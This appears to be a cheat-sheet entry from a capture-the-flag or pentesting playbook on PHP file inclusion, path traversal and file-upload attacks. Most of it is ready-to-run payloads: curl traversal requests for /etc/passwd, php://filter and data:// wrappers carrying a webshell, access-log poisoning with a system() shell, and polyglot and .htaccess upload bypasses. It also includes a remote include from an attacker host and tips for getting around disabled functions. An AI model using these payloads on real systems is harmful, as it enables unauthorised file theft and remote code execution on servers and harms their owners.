---
id: web/file-inclusion-upload
title: File Inclusion, Traversal & Upload RCE
domain: web
tags: [lfi, rfi, path-traversal, file-upload, php-filter, log-poisoning, zip-slip, phar]
triggers: [file, path, page, include, download, upload, image, avatar, pdf, template, ../, php://filter]
summary: Exploit LFI/RFI/path traversal and file upload filters to read files or achieve RCE.
---
# File Inclusion, Traversal & Upload RCE

## 1. LFI / Path Traversal
Parameters: `file=`, `page=`, `path=`, `doc=`, `template=`, `lang=`, `download=`, `img=`.
```bash
curl -sk "$T/index.php?page=../../../../etc/passwd"
curl -sk "$T/index.php?page=....//....//....//etc/passwd"     # filter bypass
curl -sk "$T/index.php?page=..%2f..%2f..%2fetc%2fpasswd"
```
- Null byte for old PHP: `%00`.
- Truncate suffix when app appends `.php`: `.../etc/passwd%00`, or use `php://filter`.
- Check `/proc/self/environ`, `/proc/self/cmdline`, app config (`/var/www/html/.env`), SSH keys, `/flag`, `/flag.txt`.

## 2. PHP Wrappers
```text
php://filter/convert.base64-encode/resource=index.php
php://filter/convert.base64-encode/resource=/etc/passwd
php://filter/read=convert.base64-encode/resource=config.php
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+
expect://id                       # if expect extension enabled
```
Decode: `curl -sk "$URL" | base64 -d > artifacts/leak.php`.

## 3. Log Poisoning -> RCE
If `access.log`/`error.log` is readable and included:
```bash
curl -sk -A '<?php system($_GET["c"]); ?>' "$T/"
curl -sk "$T/index.php?page=/var/log/apache2/access.log&c=cat%20/flag"
```
Alternatives: poison `/proc/self/environ` via `User-Agent`, session files (`/var/lib/php/sessions/sess_<PHPSESSID>`), `/var/log/nginx/access.log`, `auth.log` (SSH username).

## 4. RFI
If `allow_url_include=On`: host a PHP file on a reachable server (or use `data://`), include `http://<attacker>/shell.php?c=id`.
Even without RFI, `allow_url_fopen` can leak via `include http://...` error messages.

## 5. File Upload Bypass
- Identify validation: extension, MIME/Content-Type, magic bytes, size, content scan, filename sanitization.
- Extension bypass: `.php5`, `.phtml`, `.php.jpg`, `.phar`, `.htaccess`, trailing dot/space, `%00`, double extension `shell.php.jpg`.
- MIME: send `Content-Type: image/gif` with GIF89a header + PHP body:
```bash
printf 'GIF89a<?php system($_GET["c"]); ?>' > artifacts/shell.gif
curl -sk -F 'file=@artifacts/shell.gif;type=image/gif;filename=shell.php' "$T/upload"
```
- `.htaccess` upload: `AddType application/x-httpd-php .jpg` then upload `shell.jpg`.
- Nginx path-info: `/uploads/shell.jpg/shell.php` or `/uploads/shell.jpg%00.php`.
- Image metadata / polyglot: `exiftool -Comment='<?php system($_GET["c"]); ?>' img.jpg` (if PHP reads EXIF into included file).
- Zip upload: zip-slip (`../../var/www/html/shell.php`) and zip symlink to `/flag`.

## 6. Path Traversal in Downloads/Static
- `curl --path-as-is "$T/static/../../../../etc/passwd"` (important: `--path-as-is` prevents curl normalizing).
- Try URL-encoded and double-encoded variants (`%252e%252e%252f`).
- Check `/static/..%2f..%2f` and Windows backslash variants if applicable.

## Pitfalls
- Always use `curl --path-as-is` for traversal tests.
- Read application source via `php://filter` first — it reveals exact upload paths, disabled functions, and include roots.
- If `disable_functions` blocks `system`, use `popen`, `proc_open`, `shell_exec`, `assert`, `include` of uploaded file, or LD_PRELOAD tricks.
- Log the working traversal depth and wrapper payload in `facts.jsonl`.
